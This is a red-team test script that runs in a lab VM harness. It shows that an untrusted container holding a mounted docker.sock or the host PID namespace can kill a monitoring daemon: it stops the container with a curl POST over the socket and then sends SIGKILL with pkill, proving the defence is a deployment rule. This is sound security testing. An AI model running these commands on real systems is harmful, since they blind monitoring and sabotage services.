#!/usr/bin/env bash
# vagrant/scenarios/rt-11-9-docker-sock-kill.sh — RT-11 tier 3: trivial kill
# via docker.sock / hostPID (docs/redteam-plan.md row rt-11-9, task 5.8).
#
# THE PREMISE: the deployed attacker tier for this row is `privileged` —
# the ops mistake IS the attack surface. /var/run/docker.sock bind-mounted
# into an untrusted tenant container makes a plain curl root on the docker
# daemon: POST /containers/rt-xtcp2/stop is a one-line full blind, no caps
# needed (the socket is uid-equivalent root). With --pid host the socket is
# not even needed — SIGKILL on the host pid does the same. No daemon-side
# defense can exist (the daemon is dead), so the ONLY detector is external:
# the catcher-side arrival check (the RUNBOOK's first rule — a daemon
# cannot be its own watchdog).
#
# THE VERDICT CRITERIA (the row): the kill works from the mistake-shaped
# tenant — CONFIRMED; the defense is the deployment invariant (never share
# the socket or hostPID with untrusted tenants), documented in the RUNBOOK
# and proven here as the blast radius.
#
# VANTAGE: the rt-attacker container at the privileged tier (the deployed
# shape for this row — victim.sh mounts the socket and --pid host only
# there; the plain tier has neither, which is the invariant).
set -euo pipefail

: "${XTCP2_MODE:=host}"
: "${XTCP2_AUTH:=raw}"
: "${XTCP2_CAPS:=min}"
: "${XTCP2_ATTACKER:=privileged}"
XTCP2_EXPECT="${XTCP2_EXPECT:-CONFIRMED}"

# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/matrix.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/evidence.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/ssh.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/deploy.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/invariant.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/assert.sh"
# shellcheck source=/dev/null
source "$(dirname "${BASH_SOURCE[0]}")/../lib/metrics.sh"

xtcp2_matrix_defaults
xtcp2_preflight
evidence_init

echo "rt-11-9: evidence in $RT_EVIDENCE (docker.sock + hostPID kill)"

# --- helpers -----------------------------------------------------------------------

# catcher_lines: EMPTY on a failed read, never 0 — two failed reads as 0 = 0
# would pass the "catcher frozen" checks below (the H13 false pass).
catcher_lines() {
  vm_exec_root victim "wc -l < /var/lib/xtcp2-catcher/records.jsonl" || true
}

daemon_status() { # docker State.Status, empty if inspect fails
  vm_exec victim "sudo docker inspect rt-xtcp2 --format '{{.State.Status}}'" || true
}

daemon_is() { # daemon_is <status> — per-poll wait_for predicate
  [ "$(daemon_status)" = "$1" ]
}

catcher_gt() { # catcher_gt <lines> — per-poll wait_for predicate
  local n
  n="$(catcher_lines)"
  [ "${n:-0}" -gt "$1" ]
}

# cleanup: capture the post-mortem state, then leave the daemon running for
# the next scenario (the next xtcp2_deploy would recreate it anyway, but a
# started fleet is the tidy end state). Idempotent on every exit path.
cleanup() {
  vm_exec victim "sudo docker inspect rt-xtcp2" >"$RT_EVIDENCE/daemon-inspect.json" 2>/dev/null || true
  vm_exec_root victim "tail -n 50 /var/lib/xtcp2-catcher/records.jsonl" >"$RT_EVIDENCE/catcher-tail.jsonl" 2>/dev/null || true
  vm_exec victim "sudo docker logs rt-xtcp2 2>&1 | tail -n 40" >"$RT_EVIDENCE/daemon-tail.log" 2>/dev/null || true
  vm_exec victim "sudo docker start rt-xtcp2" >/dev/null 2>&1 || true
}
trap cleanup EXIT

# =============================================================================
# deploy + baseline
# =============================================================================

xtcp2_deploy victim attacker
wait_for 120 "daemon answers on the victim VM" vm_exec victim \
  "curl -s -m 6 -o /dev/null -w '%{http_code}' http://127.0.0.1:9088/metrics | grep -qE '^(200|401|403)\$'"
victim_still_reporting_tap

# =============================================================================
# vector A: docker.sock — the socket is uid-equivalent root on the daemon
# =============================================================================

# The mistake shape is live: the socket is inside the tenant container.
if vm_exec victim "sudo docker exec rt-attacker test -S /var/run/docker.sock"; then
  ok "the attacker tenant holds /var/run/docker.sock (the privileged-tier shape)"
else
  not_ok "the attacker tenant has no docker.sock — the vector needs the socket"
  finish rt-11-9 NA
fi

STOP_CODE="$(vm_exec victim \
  "sudo docker exec rt-attacker curl -s --max-time 20 --unix-socket /var/run/docker.sock -o /dev/null -w '%{http_code}' -X POST 'http://localhost/containers/rt-xtcp2/stop?t=5'" \
  || true)"
STOP_CODE="${STOP_CODE:-000}"
STOP_CODE="$(printf '%s' "$STOP_CODE" | tail -n1 | tr -dc '0-9')"
STOP_CODE="${STOP_CODE:-000}"
echo "$STOP_CODE" >"$RT_EVIDENCE/stop-http-code.txt"
if [ "$STOP_CODE" = "204" ]; then
  ok "docker.sock: POST /containers/rt-xtcp2/stop → 204 — a plain curl killed the daemon"
else
  not_ok "docker.sock: stop returned $STOP_CODE (expected 204)"
fi

wait_for 60 "the daemon container reaches exited (docker stop via the socket, no caps used)" daemon_is exited

# The full blind: nothing writes the catcher anymore (every record came from
# the daemon — the work containers are dumped BY it), and /metrics is dark.
# The freeze is measured from AFTER exited is confirmed — the window
# between the pre-stop snapshot and the stop landing contains live writes.
LX="$(catcher_lines)"
sleep 12
L1="$(catcher_lines)"
if num_cmp "$L1" -eq "$LX"; then
  ok "records stop: the catcher is frozen at $L1 lines (the full blind)"
elif [ -z "$LX" ] || [ -z "$L1" ]; then
  not_ok "the catcher line count is unreadable (${LX:-?} → ${L1:-?}) — the freeze is unproven"
else
  not_ok "the catcher still grew ($LX → $L1) with the daemon dead — premise violated"
fi

MET_CODE="$(vm_exec victim "curl -s --max-time 4 -o /dev/null -w '%{http_code}' http://127.0.0.1:9088/metrics" \
  || true)"
MET_CODE="${MET_CODE:-000}"
MET_CODE="$(printf '%s' "$MET_CODE" | tail -n1 | tr -dc '0-9')"
MET_CODE="${MET_CODE:-000}"
if [ "$MET_CODE" = "000" ]; then
  ok "/metrics is dark (${MET_CODE}) — no daemon-side signal exists; the only detector is the external arrival check"
else
  not_ok "/metrics still answers (${MET_CODE}) — the daemon did not die"
fi

# =============================================================================
# recovery (the harness restarts it — the attacker could too, via the socket)
# =============================================================================

vm_exec victim "sudo docker start rt-xtcp2" >/dev/null
wait_for 120 "records flow again after the restart (the socket can also restart it — same blast radius)" catcher_gt "$L1"

# =============================================================================
# vector B: hostPID — SIGKILL needs no socket at all
# =============================================================================

PIDS="$(vm_exec victim "sudo docker exec rt-attacker pgrep -x xtcp2" || true)"
echo "$PIDS" >"$RT_EVIDENCE/hostpid-pids.txt"
if [ -n "$(printf '%s' "$PIDS" | tr -d '[:space:]')" ]; then
  ok "the attacker sees the daemon's host pid(s) via --pid host ($(echo "$PIDS" | tr '\n' ' '))"
else
  not_ok "no xtcp2 host pid visible from the attacker — the hostPID vector is not live"
  finish rt-11-9 NA
fi

vm_exec victim "sudo docker exec rt-attacker sh -c 'pkill -9 -x xtcp2'" || true
wait_for 60 "the daemon container dies of SIGKILL via hostPID" daemon_is exited

# Freeze measured from AFTER exited (the vector-A window lesson: the
# pre-kill window contains the daemon's final live writes).
LY="$(catcher_lines)"
sleep 12
L3="$(catcher_lines)"
if num_cmp "$L3" -eq "$LY"; then
  ok "records stop again: the catcher is frozen at $L3 lines"
elif [ -z "$LY" ] || [ -z "$L3" ]; then
  not_ok "the catcher line count is unreadable (${LY:-?} → ${L3:-?}) — the freeze is unproven"
else
  not_ok "the catcher still grew ($LY → $L3) after the SIGKILL"
fi

# =============================================================================
# verdict
# =============================================================================

finish rt-11-9 CONFIRMED
